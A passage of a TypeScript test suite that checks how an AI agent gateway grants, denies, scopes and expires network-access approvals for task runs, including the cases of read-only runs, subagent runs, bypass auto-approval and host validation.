    });
    // an uncovered host is not "already allowed" → a new card; a covered one is
    await h.gateway.requestNetworkAccess(task, { hosts: ['api.example.com'], reason: 'r' });
    expect(h.requests).toHaveLength(1);
    // a bot policy of none is never widened by an approval
    await h.gateway.exec(task, {
      command: 'curl https://api.example.com',
      network: { mode: 'none', allowDomains: [] },
    });
    expect(backend.execs[1]!.policy.network.mode).toBe('none');
  });

  it('a denial, a turn, a subagent and a read-only run never wait for the card', async () => {
    const denied = await harness({ answer: 'denied' });
    await denied.taint.mark(BOT, CONV);
    await expect(denied.gateway.requestNetworkAccess(task, { reason: 'r' })).rejects.toMatchObject({
      code: 'APPROVAL_DENIED',
    });
    expect(denied.requests[0]!.kind).toBe('egress');

    const h = await harness();
    await h.taint.mark(BOT, CONV);
    await expect(h.gateway.requestNetworkAccess(turn, { reason: 'r' })).rejects.toMatchObject({
      code: 'RUN_READ_ONLY',
    });
    const subagent: RunIdentity = {
      runId: 'run_sub',
      botId: BOT,
      conversationId: CONV,
      loopType: 'subagent',
    };
    await expect(h.gateway.requestNetworkAccess(subagent, { reason: 'r' })).rejects.toMatchObject({
      code: 'RUN_READ_ONLY',
    });
    const readOnly = await harness({
      workdirs: {
        policyInfo: () => null,
        writeDenial: (identity: RunIdentity) =>
          identity.loopType === 'task' ? '本任务是只读任务（writes:false）' : null,
      },
    });
    await readOnly.taint.mark(BOT, CONV);
    await expect(
      readOnly.gateway.requestNetworkAccess(task, { reason: 'r' }),
    ).rejects.toMatchObject({ code: 'RUN_READ_ONLY' });
    expect(h.requests).toEqual([]);
    expect(readOnly.requests).toEqual([]);
  });

  it('bypass auto-approval has no user duration → treated as once (one command)', async () => {
    const backend = sandboxBackend();
    const h = await harness({ sandbox: backend, bypass: true });
    await h.taint.mark(BOT, CONV);
    const result = await h.gateway.requestNetworkAccess(task, { reason: 'r' });
    expect(result).toMatchObject({ already: false, duration: 'once', autoApproved: true });
    expect(scopes()).toEqual([`once:${task.runId}`]);
    await exec(h);
    expect(backend.execs[0]!.policy.network.mode).toBe('open');
    expect(scopes()).toEqual([]);
  });

  it('hosts are validated (bare domains only); invalid input fails without a card', async () => {
    const h = await harness();
    await h.taint.mark(BOT, CONV);
    await expect(
      h.gateway.requestNetworkAccess(task, { hosts: ['https://evil.example/path'], reason: 'r' }),
    ).rejects.toMatchObject({ code: 'INVALID_INPUT' });
    expect(h.requests).toEqual([]);
    expect(scopes()).toEqual([]);
  });
});

describe('D140-3 TaintService network rows', () => {
  it("consumeOnceNetwork removes only this run's once rows; expireNetworkForRun clears task and once", async () => {
    const h = await harness();
    env!.clock.set(1_000);
    await h.taint.mark(BOT, CONV);
    const runA: RunIdentity = {
      runId: 'run_a',
      botId: BOT,
      conversationId: CONV,
      loopType: 'task',
    };
    const runB: RunIdentity = {
      runId: 'run_b',
      botId: BOT,
      conversationId: CONV,
      loopType: 'task',
    };
    await h.taint.allowNetwork(runA, 'once', ['a.example'], 10_000);
    await h.taint.allowNetwork(runA, 'task', ['c.example'], 10_000);
    await h.taint.allowNetwork(runB, 'once', [], 10_000);
    await h.taint.allowNetwork(runB, 'task', ['b.example'], 10_000);
    // host-scoped rows of one run union; an unrestricted once row opens everything
    expect(await h.taint.networkAllowed(runA)).toEqual({ hosts: ['a.example', 'c.example'] });
    expect(await h.taint.networkAllowed(runB)).toEqual({});
    await h.taint.consumeOnceNetwork(runA);
    expect(await h.taint.networkAllowed(runA)).toEqual({ hosts: ['c.example'] });
    await h.taint.consumeOnceNetwork(runB);
    expect(await h.taint.networkAllowed(runB)).toEqual({ hosts: ['b.example'] });
    await h.taint.expireNetworkForRun(runA.runId);
    expect(await h.taint.networkAllowed(runA)).toBeNull();
    expect(await h.taint.networkAllowed(runB)).toEqual({ hosts: ['b.example'] });
    await h.taint.expireNetworkForRun(runB.runId);
    expect(await h.taint.networkAllowed(runB)).toBeNull();
    // rows never outlive the taint window even without consumption
    await h.taint.allowNetwork(runA, 'task', [], 999_999_999);
    expect(await h.taint.networkAllowed(runA, 1_000 + APP_TAINT_TTL_MS + 1)).toBeNull();
  });

  it('a "conversation" egress allow on another channel (all row) also opens the network', async () => {
    const h = await harness();
    env!.clock.set(1_000);
    await h.taint.mark(BOT, CONV);
    await h.taint.allowEgress(CONV, 'all', env!.clock.now() + 60_000);
    const anyRun: RunIdentity = {
      runId: 'run_x',
      botId: BOT,
      conversationId: CONV,
      loopType: 'task',
    };
    expect(await h.taint.networkAllowed(anyRun)).toEqual({});
  });
});
